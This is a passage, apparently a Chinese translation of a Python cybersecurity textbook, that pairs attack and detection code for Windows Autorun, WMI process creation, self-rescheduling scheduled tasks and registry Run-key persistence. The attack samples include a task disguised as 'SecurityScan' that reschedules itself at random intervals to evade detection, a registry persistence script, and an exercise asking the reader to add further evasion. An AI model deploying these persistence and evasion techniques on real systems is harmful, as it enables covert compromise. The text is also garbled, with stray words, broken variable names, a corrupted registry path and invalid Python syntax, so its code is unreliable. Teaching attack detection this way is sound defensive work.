上一节使用 Windows 自动运行向目标计算机投递恶意软件。如果此计算机上启用了自动运行——或者用户执行了恶意文件——那么攻击者就获得了对目标系统的访问权限和代码执行能力。

**第 2 章** ■ **获取初始访问权限 35**

#### AutorunDetection.py

```python
import win32con
from win32api import GetLogicalDriveStrings
from win32file import GetDriveType
import os.path
import psutil

def GetRemovableDrives():
    driveStrings = GetLogicalDriveStrings()
    drives = [item for item in driveStrings.split("\x00") if item]
    return [drive for drive in drives if GetDriveType(drive) is win32con.DRIVE_REMOVABLE]

def CheckAutorun:
    filename = drive+"Autorun.inf"
    if os.path.isfile(filename):
        print("Autorun file at %s" % filename)
        with open(filename,"r") as f:
            for line in f:
                if line.startswith("Open"):
                    ind = line.index("=")
                    return line[ind+1:].rstrip()
    else:
        return None

def DetectAutorunProcess(executable):
    for proc in psutil.process_iter():
        if executable == proc，proc.name():
            print("Autorun file running with PID %d" % proc.pid)

for drive in GetRemovableDrives():
    executable = CheckAutorun(drive)
    if executable:
        DetectAutorunProcess(executable)
```

代码文件 `AutorunDetection.py` 旨在帮助防御者识别和应对其系统上的自动运行威胁。此代码确定可移动驱动器是否包含 `Autorun.inf` 文件，如果是，则检查它所指向的可执行文件是否正在系统上运行。

#### 识别可移动驱动器

识别可移动驱动器上 `Autorun.inf` 文件的第一步是识别连接到计算机的可移动驱动器。Python 的 `win32api` 和 `win32file` 包使这成为可能。

`win32api` 包包含一个名为 `GetLogicalDriveStrings` 的函数。此函数将输出计算机上驱动器标签的列表，以 NULL 字符（`\x00`）分隔。基于此分隔符拆分此字符串可获得驱动器标签列表。

但是，此驱动器标签列表还包括本地驱动器，例如 `C:\` 驱动器。可以使用 `win32file` 中的 `GetDriveType` 函数来过滤可移动驱动器。如果 `GetDriveType` 的结果是 `win32con.DRIVE_REMOVABLE`，则指示的驱动器标签代表可移动媒体。

#### 查找自动运行脚本


 
在识别出系统上的可移动驱动器后，下一步是检查它们是否包含自动运行脚本。这包括查找可移动驱动器上的`Autorun.inf`文件。

`CheckAutorun`函数使用`os.path.isfile`函数来检查可移动驱动器上是否存在名为`Autorun.inf`的文件。如果存在，代码会解析该文件以确定加载可移动媒体时将执行哪个可执行文件。

#### 检测自动运行进程

在确认可移动驱动器上存在`Autorun.inf`文件并提取其目标可执行文件后，下一步是确定该目标可执行文件是否正在系统上运行。`DetectAutorunProcess`函数使用`psutil`包来实现这一点。

Python 的`psutil`包提供了与 Linux 系统上`ps`命令类似的功能。调用其`process_iter()`允许我们在`for`循环中遍历系统上的所有进程。对于每个进程，我们检查其名称是否与从`Autorun.inf`文件中提取的名称匹配。如果是，程序将打印该进程的进程 ID（PID），以便进行进一步调查或终止。

### 运行代码

运行`AutorunDetection`将产生类似于以下的输出：

```
>python AutorunDetection.py

Autorun file at X:\Autorun.inf

Autorun file running with PID 6320

Autorun file running with PID 13912
```

该代码旨在检测`Autorun.inf`文件，识别它们指向的可执行文件，并确定该可执行文件的任何运行实例的 PID。前面的输出显示在`X:`驱动器上检测到了一个自动运行文件，并且有几个与该可执行文件关联的进程当前正在系统上运行。

## 总结

MITRE ATT&CK 框架中的初始访问战术描述了用于入侵目标系统的潜在技术和攻击向量。该战术包含九种技术，包括有效账户和通过可移动介质复制。

本章探讨了如何使用 Python 来实现这两种技术以及如何防御它们。第一个示例演示了使用 Python 对 SSH 和 Telnet 服务器进行凭据填充攻击，以及如何使用 Windows 事件日志检测这些攻击。第二个示例探讨了使用 Python 和 Windows 的自动运行功能，以及如何识别使用自动运行启动的可执行文件和进程。

## 建议练习

1. `TestDefaultCredentials`对 SSH 和 Telnet 服务器执行凭据填充攻击。修改代码使其也适用于其他协议，如 FTP 或 SMTP。

2. 目前，`ValidAccountDetection`仅打印特定用户账户的失败登录尝试次数。修改代码以执行额外的行为分析，例如使用日志文件中的时间戳来检测突然的登录尝试激增。

3. `AutorunDetection`使用`psutil`库确定进程的 PID。修改代码以提供有关可疑进程的额外信息，例如它们的创建时间或父 PID。

# 实现代码执行

在第 2 章"获取初始访问权限"中，我们探讨了攻击者如何使用 Python 获取对目标环境的初始访问权限。本章重点介绍如何利用这种初始访问权限在目标系统上实现代码执行。

这一目标由 MITRE ATT&CK 框架中的执行战术涵盖。图 3.1 显示了与该战术相关的 12 种技术和各种子技术。

**图 3.1：** MITRE ATT&CK：执行

本章将深入探讨其中的两种技术： refurbish Windows Management Instrumentation 和计划任务/作业。以下各节中的代码示例将演示如何使用 Python 利用这些技术实现代码执行，以及防御者如何使用 Python 检测和调查这些攻击。

本章的代码示例存档可在[`www.wiley.com/go/pythonforcybersecurity`](https://www.wiley.com/go/pythonforcybersecurity)找到，包含以下示例代码文件：

- `WMIExecution.py`
- `WMIDetection.py`
- `TaskScheduler.py`
- `ScheduleTracker.py`

## Windows Management Instrumentation

Windows Management Instrumentation（WMI）旨在简化系统管理员的工作。借助 WMI，管理员可以使用相同的命令来管理本地和远程——通过服务器消息块（SMB）和远程过程调用服务（RPCS）——机器。

WMI 对管理员来说可能是一个福音，但其丰富的功能集对网络犯罪分子来说同样具有不可估量的价值。使用 WMI，攻击者可以在本地或远程机器上实现代码执行，以及执行侦察和其他任务。

### 使用 WMI 执行代码

WMI 可通过命令提示符和专用 Python 库直接访问。许多 WMI 命令也可以使用 Windows PowerShell 执行。

#### WMIExecution.py

```python
import subprocess,wmi

def WMIProcessCreation(name):
    c = wmi.WMI()
    processID,returnValue = c.Win32_Process.Create(CommandLine=name)
    print("Process %s created with PID %d" %(name,processID))

def PSProcessCreation(name):
    command = ["powershell",
               "& { invoke-wmimethod win32_process -name create -argumentlist notepad.exe | select ProcessId | % { $_.ProcessId } | Write-Host }"]
    p = subprocess.run(command,shell=True,capture_output=True)
    if p.returncode == 0:
        print("Process %s created with PowerShell, PID %s" %
              (name, p.stdout.decode("utf-8")))

command = "notepad.exe"
WMIProcessCreation(command)
PSProcessCreation(command)
```

代码示例`WMIExecution.py`使用 Python `wmi`库和 PowerShell 代码来实现代码执行。在本例中，目标是启动`notepad.exe`，但任何有效的终端命令都可以通过这种方式启动。

#### 使用 WMI 创建进程

在命令提示符下，输入`wmic process call create "notepad.exe"`将启动记事本的一个实例。虽然我们可以直接使用`os.system`或`subprocess`来使用此命令，但 Python 还提供了一个`wmi`库来公开此功能。

在前面的代码中，我们创建了`wmi.WMI()`的一个实例，称为`c`。进一步调用`c.Win32_Process.Create`允许我们启动记事本进程。此调用返回结果进程的进程 ID（PID）以及错误代码。

#### 使用 PowerShell 启动进程

如前所述，我们可以使用 PowerShell 命令实现相同的目标。在这种情况下，不存在 Python 库，因此我们需要使用`subprocess.run`来调用 PowerShell。

在前面的代码示例中，`subprocess.run`执行的命令包含几个通过管道链接在一起的不同命令。这些命令的各个部分执行以下操作：

- `powershell`：这是我们要运行的终端命令。PowerShell 应该在系统路径上，因此我们可以直接通过名称调用它，让 Windows 找到适当的可执行文件。
- `invoke-wmimethod win32_process`：此参数说明我们要运行 PowerShell 的进程命令之一。
- `-name create`：这标识了我们要执行的具体操作（进程创建）。
- `-argumentlist <name>`：我们向此 PowerShell 函数传递一个参数：要在新进程中执行的命令（即运行记事本）。
- `select ProcessId`：这选择新运行进程的 ProcessId 属性（pid）。
- `%{ $_.ProcessId}`：这获取管道中的当前值（ProcessId）并准备将其传递给`Write-Host`。
- `Write-Host`：这将 ProcessId 的值打印到终端。


 
执行此命令会运行目标进程并打印其进程 ID。返回码为 0 表示 PowerShell 命令执行成功，我们的记事本实例已启动。

### 运行代码

既然我们已经了解了 `WMIExecution` 的工作原理，现在来运行它。这应该会产生类似如下的输出：

```
>python WMIExecution.py

Process notepad.exe created with PID 19944

Process notepad.exe created with PowerShell
```

`WMIExecution` 尝试执行两次记事本，一次使用 Python 的 `wmi` 库，一次使用 PowerShell。上述输出显示了两个成功的进程启动，并包含了使用 `wmi` 库启动的进程的 PID（`19944`）。

## 针对防御者的 WMI 事件监控

在上一节中，我们探讨了使用 WMI 实现代码执行的两种方式。防御这种技术需要具备监控 WMI 事件的能力。

### WMIDetection.py

```python
import win32evtlog

import xml.etree.ElementTree as ET

server = "localhost"

logtype = "Microsoft- Windows- WMI- Activity/Trace"

flags = win32evtlog.EvtQueryForwardDirection

query = "*[System[EventID=23]]"

def GetEventLogs():

q = win32evtlog.EvtQuery(logtype,flags,query)

events = ()

while True:

e = win32evtlog.EvtNext(q,100,-

1,0)

if e:

events = events + e

else:

break

return events

def ParseEvents(events):

for event in events:

xml = win32evtlog.EvtRender(event,1)

root = ET.fromstring(xml)

path = './{*}UserData/{*}ProcessCreate/{*}'

name = root.findall(path+'Commandline')[0].text

pid = root.findall(path+'CreatedProcessId')[0].text

print("Process %s launched with PID %s" % (name,pid)) events = GetEventLogs()

ParseEvents(events)
```

`WMIDetection.py` 代码示例演示了如何使用 Windows 事件日志来检测利用 WMI 进行代码执行的行为。该代码识别进程创建事件，并输出可执行文件名称和 PID。

### Windows 事件日志中的 WMI

在第 2 章中，我们查看了 Windows 安全日志，并使用它来检测尝试性的凭据填充攻击。在本节中，我们需要查看不同的日志文件。

WMI 日志默认未启用。要启用必要的日志文件，请执行以下步骤：

1. 打开事件查看器。
2. 在"查看"菜单中，单击"显示分析日志和调试日志"。
3. 在侧边栏中，浏览到 `Applications and Service Logs\Microsoft\ Windows\WMI Activity`。
4. 打开此文件夹以显示调试、操作和跟踪日志。
5. 右键单击"跟踪"，然后单击"启用日志"。

这将在您的系统上启用 WMI 日志记录。运行上一节中的代码应该会创建一些进程创建日志条目，如图 3.2 所示。这不是一个良好的长期解决方案，因为它会迅速填满日志文件。但是，它对于调试很有用。

图  datas 3.2 中的示例日志条目的 UserData 部分 inaugurates 我们正在查看一个用于进程创建的 WMI 日志条目，其事件 ID 为 23。此外，我们在命令行中看到执行的命令（`notepad.exe`）和所创建进程的 PID（`8248`）。这为额外的调查和事件响应提供了一个起点。

![Image 11](img/index-66_1.png)

![Image 12](img/index-66_2.png)

**图 3.2：** WMI 事件日志条目示例

### 在 Python 中访问 WMI 事件日志

既然我们已经在事件查看器中查看了示例日志，下一步就是在 Python 中访问相同的数据。为此，我们将像之前一样使用 `win32evtlog` 库，但我们将以不同的方式访问记录。这样做的原因是，应用程序和服务日志对我们之前使用的函数不可访问。

对于此示例，我们将使用 `EvtQuery` 函数来请求一组事件日志。此函数接受四个参数：

- **Path：** 路径是我们要访问的日志文件的名称。对于 WMI 事件，这是 `Microsoft- Windows- WMI- Activity/Trace`。
- **Flags：** 与前面的示例一样，我们可以指定定义如何搜索日志条目的标志。我们将使用 `EvtQueryForwardDirection` 执行从旧到新的顺序搜索。
- **Query：** 查询定义我们要访问的日志，基于我们在图 3.2 中看到的日志条目结构。在这种情况下，我们想要事件 ID 为 23 的日志条目。为此，我们使用查询 `*[System[EventID=23]]`。
- **Session：** `Session` 的值可以指向远程计算机，或者设置为 `None` 以表示本地计算机。

执行查询会产生一组结果。但是，我们需要调用 `EvtNext` 来实际访问这些结果。此函数接受查询对象、要访问的结果数量、超时值（`-1` 表示无超时）以及必须为 0 的标志作为输入。提取所有事件条目后，`GetEventLogs` 函数将它们返回给主函数。

### 处理事件日志 XML 数据

虽然 `EvtQuery` 和 `EvtNext` 函数可以使查询和处理事件数据变得更加容易，但它们不会以易于阅读的格式提供数据。要访问我们日志条目中的数据，我们需要将它们转换为 XML 并提取相关字段。

要将日志条目转换为 XML，我们将在 `win32evtlog` 中使用 `EvtRender` 函数。

然后，我们将使用 `xml.etree.ElementTree.fromstring` 函数将生成的 XML 字符串转换为可用的格式。

图 3.3 显示了生成的 XML 对象示例。

如图 3.3 所示，XML 的结构与图 3.2 中所示的示例完全相同。根 `Event` 节点有两个子节点：`System` 和 `UserData`。在 `UserData` 节点内是 `ProcessCreate`，我们可以在其中找到我们需要的数据：`Commandline` 和 `CreatedProcessId`。

![Image 13](img/index-68_1.png)

**图 3.3：** WMI 日志条目 XML

虽然 `ElementTree` 允许我们将 XML 字符串转换为可用的格式，但它不允许按节点标签进行查询。我们需要相对于根节点访问 `Commandline` 和 `CreatedProcessId`，这可以通过使用 `root.findall()` 方法的 XML 查询来完成。这些 XML 查询分别是 `root.findall('./{*}UserData/{*}ProcessCreate/{*}Commandline')` 和 `root.findall('./{*}UserData/{*}ProcessCreate/{*}CreatedProcessId')`。这些函数调用返回与 XML "XPath" 搜索匹配的结果数组，然后我们需要索引第一个条目并检索文本。

访问这些值后，我们可以打印执行的命令和所创建进程的 PID。此信息可用于执行进一步的调查或在需要时终止进程。

### 运行代码

`WMIDetection` 的目标是识别通过 `WMIExecution` 或类似工具使用 WMI 执行的进程。回想一下，运行 `WMIExecution` 产生了类似如下的输出：

```
>python WMIExecution.py

Process notepad.exe created with PID 19944

Process notepad.exe created with PowerShell
```

现在，尝试运行 `WMIDetection` 并观察输出。

```
>python WMIDetection.py

Process notepad.exe launched with PID 19944

Process notepad.exe launched with PID 9208
```

如图所示，`WMIDetection` 正确识别了使用 WMI Python 库创建的进程，其 PID 为 `19944`。它还检测到了使用 PowerShell 创建的进程，并确定了其 PID，在此示例中为 `9208`。

## 计划任务/作业

在获得对目标系统的访问权限时，攻击者可能无法直接执行其恶意代码。他们的能力可能受到所利用漏洞的类型及其存在限制的影响。


 
 绕过这些限制的一种方法是利用任务调度。定义计划任务不仅能使攻击者实现代码执行，还能通过打断攻击链来使取证调查更加复杂。在某一时刻获得系统的初始访问权限，但仅在未定义（或随机）的时间间隔运行代码，这使得将这两个事件关联起来变得更加困难。

#### 调度恶意任务

Windows 操作系统通过 `schtasks` 程序支持任务调度。在 `*nix` 系统上，`cron` 程序提供类似功能，允许将任务安排在特定时间运行或以一定间隔重复执行。

#### TaskScheduler.py

```python
import os, random

from datetime import datetime,timedelta

if os.system("schtasks /query /tn SecurityScan") == 0: os.system("schtasks /delete /f /tn SecurityScan") print("I am doing malicious things")

filedir = os.path.join(os.getcwd(),"TaskScheduler.py") maxInterval = 1

interval = 1+(random.random()*(maxInterval-

1))

dt = datetime.now() + timedelta(minutes=interval)
```

*(续)*

```python
t = "%s:%s" % (str(dt.hour).zfill(2),str(dt.minute).zfill(2)) d = "%s/%s/%s" % (str(dt.month).zfill(2),str(dt.day).zfill(2),dt.year) os.system('schtasks /create /tn SecurityScan /tr \"%s\" /sc once \

/st %s /sd %s' % (filedir,t,d))

input()
```

所示的 `TaskScheduler.py` 代码示例演示了在 Windows 上使用 `schtasks` 调度恶意任务。在每次重复时，代码执行一些恶意功能，然后安排自身在随机间隔后再次运行。

#### 检查计划任务

普通 Windows 机器有许多不同的计划任务，这意味着恶意任务很容易淹没在噪声中。然而，这只有在恶意任务没有做出引人注目的事情时才成立，例如在计划任务列表中充斥自身的多个副本。

在调度新的恶意任务之前，`TaskScheduler` 会检查该任务是否已存在于任务列表中。这是通过调用 `os.system`（允许代码在 Windows 命令提示符下运行）并执行命令 `schtasks /query /tn SecurityScan` 来实现的。该命令调用 `schtasks` 程序，声明要查询任务列表，并查找任务名称（`/tn`）为 `SecurityScan` 的任务。

如果该任务存在于列表中，则使用 `schtasks /delete /f /tn SecurityScan` 将其删除。在此命令中，`/f` 标志抑制确认警告，使命令能够静默完成。

#### 调度恶意任务

删除其任务的任何先前实例后，`TaskScheduler` 执行其恶意功能（打印 `I am doing malicious things`）。完成后，它开始调度任务的下一次迭代。

该代码设计为在具有固定最大值的随机间隔运行。这是通过命令 `1+(random.random()*(maxInterval-1))` 计算的，它使用 `random.random` 创建 0 到 1 之间的值，并将其转换为 1 到最大值之间的范围。

由于在前面的代码中该值设置为 1，任务将每分钟运行一次，但此值可以增加。与定期运行的任务相比，随机间隔可以使恶意代码更不可预测且更难以检测。

要使用 `schtasks` 调度任务，我们需要能够指定其运行时间。为此，我们可以使用 Python `datetime` 库中的 `datetime.now()` 和 `timedelta` 函数。`timedelta` 函数允许我们将间隔转换为分钟，并将其加到使用 `datetime.now()` 计算的当前时间上。结果存储在 `dt` 中。

由此，我们可以使用字符串操作计算确切的时间 `t` 和日期 `d`。命令 `"%s:%s" % (str(dt.hour).zfill(2),str(dt.minute).zfill(2))` 创建一个包含两个以冒号分隔的字符串的字符串。这些值通过从 `dt` 中提取小时和分钟值并将其格式化为两位数（即 `08` 而不是 `8`）来计算。结果将是一个类似 `08:45` 的时间，日期通过类似的过程计算（格式为 `MM/DD/YYYY`）。

计算下一次迭代的日期和时间后，我们可以调用 `schtasks` 来调度任务。此调用使用以下参数：

- `/create`：创建新任务
- `/tn`：将任务名称指定为 `SecurityScan`
- `/tr`：指示要在该时间运行的任务（我们的恶意文件）
- `/sc`：定义任务应重复的频率（`once`）
- `/st`：设置任务应运行的时间
- `/sd`：设置任务应运行的日期

运行此命令后，任务即被调度，恶意代码将在指定时间再次运行。

### 运行代码

`TaskScheduler` 创建一个恶意计划任务。运行它以产生类似于此处所示的输出：

```
>python TaskScheduler.py

ERROR: The system cannot find the file specified.

I am doing malicious things

SUCCESS: The scheduled task "SecurityScan" has successfully been created
```

输出的第一行是一个 `ERROR`，指出系统找不到指定的文件。此错误是由检查计划任务是否已存在产生的。由于不存在，因此产生此错误，但代码继续运行。

接下来是程序的恶意功能（打印 `I am doing malicious things`），后跟一条 `SUCCESS` 消息。此消息表明任务已成功调度。

由于最大间隔设置为一分钟，任务的下一次迭代应该很快发生。当它发生时，应该产生类似以下的输出：

```
Folder: \

TaskName Next Run Time Status

======================================== ====================== ========

=======

SecurityScan N/A Running SUCCESS: The scheduled task "SecurityScan" was successfully deleted.

I am doing malicious things

SUCCESS: The scheduled task "SecurityScan" has successfully been created
```

在此输出中，我们看到一个包含单个任务信息的表格：`SecurityScan`。我们的任务目前没有下一次运行时间，因为它被设置为仅运行一次。然而，一旦任务被成功删除并执行其恶意功能，程序就会安排自身在未来再次运行。

`TaskScheduler` 设计为像真正的恶意软件样本一样无限期运行。要终止它，请在命令提示符下键入以下命令：`schtasks /delete /f /tn SecurityScan`。这与 `TaskScheduler` 用于终止其先前迭代的命令相同，并将从您的系统中删除计划任务。

### 防御者的任务调度

上一节讨论了攻击者如何使用计划任务在 Windows（以及 Linux）上自动执行恶意代码。另一方面，防御者可以监控计划任务以识别和响应这种实现执行的手段。

#### ScheduleTracker.py

```python
import os,pathlib,subprocess

def CheckValidTask(creator,task):

allowlist = ["Microsoft","Mozilla", "Adobe Systems Incorporated"]

extensions = [".exe", ".py",".dll"]

trusted = [creator for x in allowlist if creator.startswith(x)]

executable = [task for ext in extensions if ext in task]

if executable:

exe = task.split(" ")[0]

p = os.path.expandvars(exe).lower()

if p.startswith(r"c:\\windows\\system32") or \

p.startswith(r"c:\windows\system32"):

return True

else:

return trusted
```

```python
else:

return True

output = str(subprocess.check_output(

"schtasks /query /v /fo csv /nh",

shell=True)).split("\\r\\n")

results = [o.split(',') for o in output]

for res in results:

result = [x.strip("\"") for x in res]

if len(result) > 8:

name = result[1]

creator = result[7]
```


 
 ```
task = result[8]

if not CheckValidTask(creator,task):

print("%s, %s, %s" % (name, creator,task))
```

代码示例 `ScheduleTracker.py` 实现了这一功能。与前面的示例类似，它使用 `schtasks` 查看计划任务。不过，这段代码会检查这些任务，寻找异常或潜在恶意行为的证据。

#### 查询计划任务

在上一节中，我们看到 `schtasks` 的 `/query` 参数允许我们请求计划任务的信息。当时，我们正在查找一个特定的、已知的任务名称（`SecurityScan`）。此代码示例请求完整的计划任务列表。

之前，我们使用 `os.system` 调用 `schtasks`，因为我们主要关心返回值。返回值为 `0` 表示任务存在，而非零值表示查找不存在任务时出错。

在本练习中，我们需要访问 `schtasks` 调用产生的任务列表。要访问终端命令的输出，我们调用 `subprocess.check_output` 而不是 `os.system`。

我们对 `schtasks` 的调用看起来也不同。现在，我们使用 `/v` 选项请求详细输出，用 `/fo csv` 指定 CSV 输出格式，并用 `/nh` 关闭表格标题。结果是一个条目列表（由 `/r/n` 分隔），包含逗号分隔的值。

我们用几次 `split` 函数调用将这些分成单独的值。第二次调用使用 Python 列表推导式来实现，如命令 `results = [o.split(',') for o in output]` 所示。这是一种更紧凑、更高效的写法，等同于以下代码：

```
results = []

for o in output:

results = results + o.split(',')
```

#### 识别可疑任务

提取计划任务条目列表后，我们遍历每个条目以寻找异常迹象。这包括使用另一个列表推导式去除每个条目的引号，提取任务创建者和指令，并将这些传递给 `CheckValidTask`。

`CheckValidTask` 函数使用几个不同的标准来确定任务是否可信。第一个标准是某些任务创建者的允许列表。如果任务由 Microsoft、Mozilla 或 Adobe 创建，则自动视为可信。

这有助于简化列表，但存在遗漏伪造作者任务的风险。

除了检查任务的作者外，该函数还查看任务描述。像上一节中创建的任务那样，以调用可执行文件开头的任务更有可能是恶意的，而非像 `COM Handler` 这样的描述作为其说明的任务。

对于设计为运行可执行文件的任务，`CheckValidTask` 测试该可执行文件是否位于 Windows `System32` 文件夹中（许多有效任务位于此处）。这是通过展开文件路径（以消除 `%windir%` 或 `%SystemRoot%` 等变量）并将其与路径 `C:\Windows\System32` 进行比较来实现的。

如果任务包含可执行文件名称且不在 `System32` 文件夹中，其有效性取决于其创建者是否在允许列表中。否则，该任务被列为可信。

### 运行代码

`TaskScheduler` 旨在创建一个名为 `SecurityScan` 的恶意计划任务。运行 `ScheduleTracker` 应该会产生类似以下的输出：

```
>python ScheduleTracker.py

\\G2MUpdateTask- S- 1- 5- 21- 524849353- 310586374- 791561826- 1001, DESKTOP- R40
BBJ1\\hepos,0 C:\\Users\\hepos\\AppData\\Local\\GoToMeeting\\19796\\g2mup date.exe

\\G2MUploadTask- S- 1- 5- 21- 524849353- 310586374- 791561826- 1001, DESKTOP- R40
BBJ1\\hepos, C:\\Users\\hepos\\AppData\\Local\\GoToMeeting\\19796\\g2mup load.exe

\\Microsoft_Hardware_Launch_ipoint_exe, N/A, c:\\Program Files\\Microsoft Mouse and Keyboard Center\\ipoint.exe

\\Microsoft_Hardware_Launch_itype_exe, N/A, c:\\Program Files\\Microsoft Mouse and Keyboard Center\\itype.exe

\\Microsoft_Hardware_Launch_mousekeyboardcenter_exe, N/A, c:\\Program Fi les\\Microsoft Mouse and Keyboard Center\\mousekeyboardcenter.exe

\\SecurityScan, DESKTOP-
R40BBJ1\\hepos, C:\\Users\\hepos\\Documents\\Tas
kScheduler.py
```

显示的许多结果都是良性的，但恶意的 `SecurityScan` 进程出现在最后一个条目中。结果还显示了任务的创建者以及在下一次计划间隔要执行的命令。

## 小结

本章探讨了 MITRE ATT&CK 框架的执行战术。更具体地说，我们研究了如何使用 Python 利用和检测 Windows 上的 Autorun，以及如何创建和识别计划任务。

在第一个示例中，Python 脚本被打包到 PE 文件中，并设置为 Autorun 文件的目标。下一节演示了 Python 如何检测 Autorun 文件并识别它们启动的进程。

另外两个示例使用 Windows `schtasks` 程序进行任务自动化。第一个示例创建任务以在随机间隔运行自身，而第二个示例检查计划任务列表中是否存在异常和潜在恶意的条目。

## 建议练习

1. `WMIDetection` 使用 Windows 事件日志来识别使用 WMI 启动的进程的 PID。利用此 PID，使用 `psutil` 和其他 Python 库收集有关该进程和可执行文件的更多信息。

2. `TaskScheduler` 在随机间隔运行以使检测更加复杂。修改代码以添加额外的规避功能，例如更改目标可执行文件的名称和位置。

3. `ScheduleTracker` 了解潜在恶意任务的名称和目标。利用这些信息来了解更多关于可执行文件及其当前执行状态的信息。

---

# 第 4 章

## 维持持久化

在第 3 章"实现代码执行"中，我们讨论了攻击者可以使用 Python 在目标系统上实现代码执行的一些方法。在本章中，我们将探讨如何使用 Python 来帮助利用持久化机制来巩固这一立足点。

MITRE ATT&CK 框架的持久化战术描述了 19 种不同的实现技术，如图 4.1 所示。

**图 4.1：** MITRE ATT&CK：持久化

在本章中，我们将探讨此战术下的"启动或登录自动启动执行"和"劫持执行流程"技术。代码示例将演示修改 Windows 注册表如何使代码在启动或登录时自动运行，以及如何修改 Windows 路径。我们还将了解如何使用 Python 代码检测这两种持久化技术。

本章的代码示例存档可在 [`www.wiley.com/go/pythonforcybersecurity`](https://www.wiley.com/go/pythonforcybersecurity) 找到，包含以下示例代码文件：

- `RegAutorun.py`
- `DetectRegistryAutorun.py`
- `ChangePath.py`
- `DetectPathModificationRegistry.py`
- `DetectPathModificationEvent.py`

## 启动或登录自动启动执行

在启动或用户登录时运行脚本的能力是操作系统的重要组成部分。任何操作系统都有一系列复杂的任务，使其能够从完全非活动状态转变为功能完备的计算机。

除了自身的程序外，操作系统还允许用户定义在启动或用户登录时运行的自己的脚本。这些脚本可用于执行企业安全策略、显示隐私通知等。

然而，这种自动执行代码的能力对于在受损系统上实现持久化也很有价值。当你遇到电脑问题时，任何人问的第一个问题都是"你试过关机再开机吗？"如果恶意软件在重启或用户认证时自动运行，那么这样做对解决问题毫无帮助。

### 利用注册表自动运行


 
 启动或登录自动执行技术可以通过多种方式实现。不同的操作系统有各自的实现方式，有些甚至有多种不同的方法。

在 Windows 中，让程序在启动或用户登录时自动运行的一种方法是使用 Windows 注册表。Windows 注册表存储了 Windows 操作系统及其上运行的应用程序的配置信息。

在这些配置数据中，有一组 Windows 自动运行键。存储在这些位置的值指向可执行文件或 shell 脚本，这些脚本在每次启动或用户登录时运行一次或每次都会运行。

## 第 4 章 ■ 维持持久性 57

#### RegAutorun.py

```
import os, shutil, winreg

file Coordination os.path.join(os.getcwd(),"Temp")

filename = "benign.exe"

filepath = os.path.join(filedir,filename)

if os.path.isfile(filepath):

os.remove(filepath)

# Use BuildExe to create malicious executable

os.system("python BuildExe.py")

# Move malicious executable to desired directory

shutil.move(filename,filedir)

# Windows default autorun keys:

reghive = winreg.HKEY_CURRENT_USER

# HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run

# regpath = "SOFTWARE\Microsoft\Windows\CurrentVersion\Run"

# HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\RunOnce

# regpath = "SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce"

# reghive = winreg.HKEY_LOCAL_MACHINE

# HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Run regpath = "SOFTWARE\Microsoft\Windows\CurrentVersion\plaRun"

# HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\RunOnce

# regpath = "SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce"

# Add registry autorun key

key = winreg.OpenKey(reghive,regpath,0,access=winreg.KEY_WRITE) winreg.SetValueEx(key,"SecurityScan",0,winreg.REG_SZ,filepath)
```

代码示例 `RegAutorun.py` 利用这些自动运行键来实现持久性。通过向其中一个自动运行键添加名为 `SecurityScan` 的值，相应的文件（转换为独立可执行文件的 Python 脚本）被安排在未来执行。

#### Windows 注册表和自动运行键

Windows 注册表可以使用内置的注册表编辑器工具进行查看和修改，该工具可从"开始"菜单中的 Windows 管理工具找到，或在命令提示符下输入 `regedit` 打开。图 4.2 显示了注册表编辑器中 Windows 注册表的结构。

![Image 15](img/index-80_1.png)

![Image 16](img/index-80_2.png)

![Image 17](img/index-80_3.png)

**58**

**第 4 章** ■ **维持持久性**

**图 4.2：** Windows 注册表

Windows 注册表的组织方式类似于文件系统，注册表键表示为目录，值表示为文件。顶级键称为 *hives*（配置单元），因此缩写为 `HKEY`，代表"hive key"（配置单元键）。

如图 4.2 所示，注册表键可以保存一个默认（未命名）值，以及可能的其他命名值和嵌套键。这些键的路径工作方式与文件系统相同，因此图 4.2 中所示的 `Path` 值的注册表路径为 `Computer\HKEY_LOCAL_MACHINE\SOFTWARE\7-Zip`。

Windows 操作系统有几个不同的位置用于存储自动运行键：

- `HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Run`
- `HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce`

![Image 18](img/index-81_1.png)

**第 4 章** ■ **维持持久性 59**

- `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Run`
- `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce`

正如底层键的名称所示，有些键表示程序应该只执行一次，而其他的则应在每次系统启动或用户登录时执行。位于 `HKEY_CURRENT_USER` (`HKCU`) 中的键在登录时执行，而 `HKEY_LOCAL_MACHINE` (`HKLM`) 中的键在启动时运行。

图 4.3 显示了存储在 `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run` 的值的示例。

**图 4.3：** 自动运行键示例

如图所示，这些值中的大多数都与合法的 Windows 功能相关联，如 `C:\Windows\System32\` 中的文件位置所示。最下面一个是用于控制鼠标按钮的应用程序，因此它也有在系统启动时运行的合法需求。

关于 Windows 自动运行键，最后要注意的是，我们关注的是与当前用户账户相关的键，即 `HKLM` 和 `HKCU` 配置单元中的键。然而，系统中还有其他用户账户。

Windows 注册表中的 `HKEY_USERS` 配置单元缓存了不同登录用户账户和组的配置信息。图 4.4 显示了这个配置单元。

如图所示，各种账户由其 Windows 安全标识符（SID）表示。在图中，缓存于 `HKEY_USERS\S-1-5-21-524849353-310586374-791561826-1001` 的信息与 `HKEY_CURRENT_USER` 属于同一用户账户。

通过选择正确的 SID，用户可以更改另一个用户的缓存注册表数据。这使得可以通过在 `HKU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Run` 和 `HKU\<SID\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce` 中添加值，为其他用户账户添加自动运行键。

![Image 19](img/index-82_1.png)

**60**

**第 4 章** ■ **维持持久性**

**图 4.4：** HKEY_USERS 注册表配置单元

#### 使用 Python 修改自动运行键

Python 的 `winreg` 库使攻击者能够轻松地向注册表中的自动运行键添加值。在上面的代码示例中，大部分代码与将 Python 脚本转换为可执行文件以及选择要修改的自动运行位置有关。相关的两行代码如下：

```
key = winreg.OpenKey(reghive,regpath,0,access=winreg.KEY_WRITE)
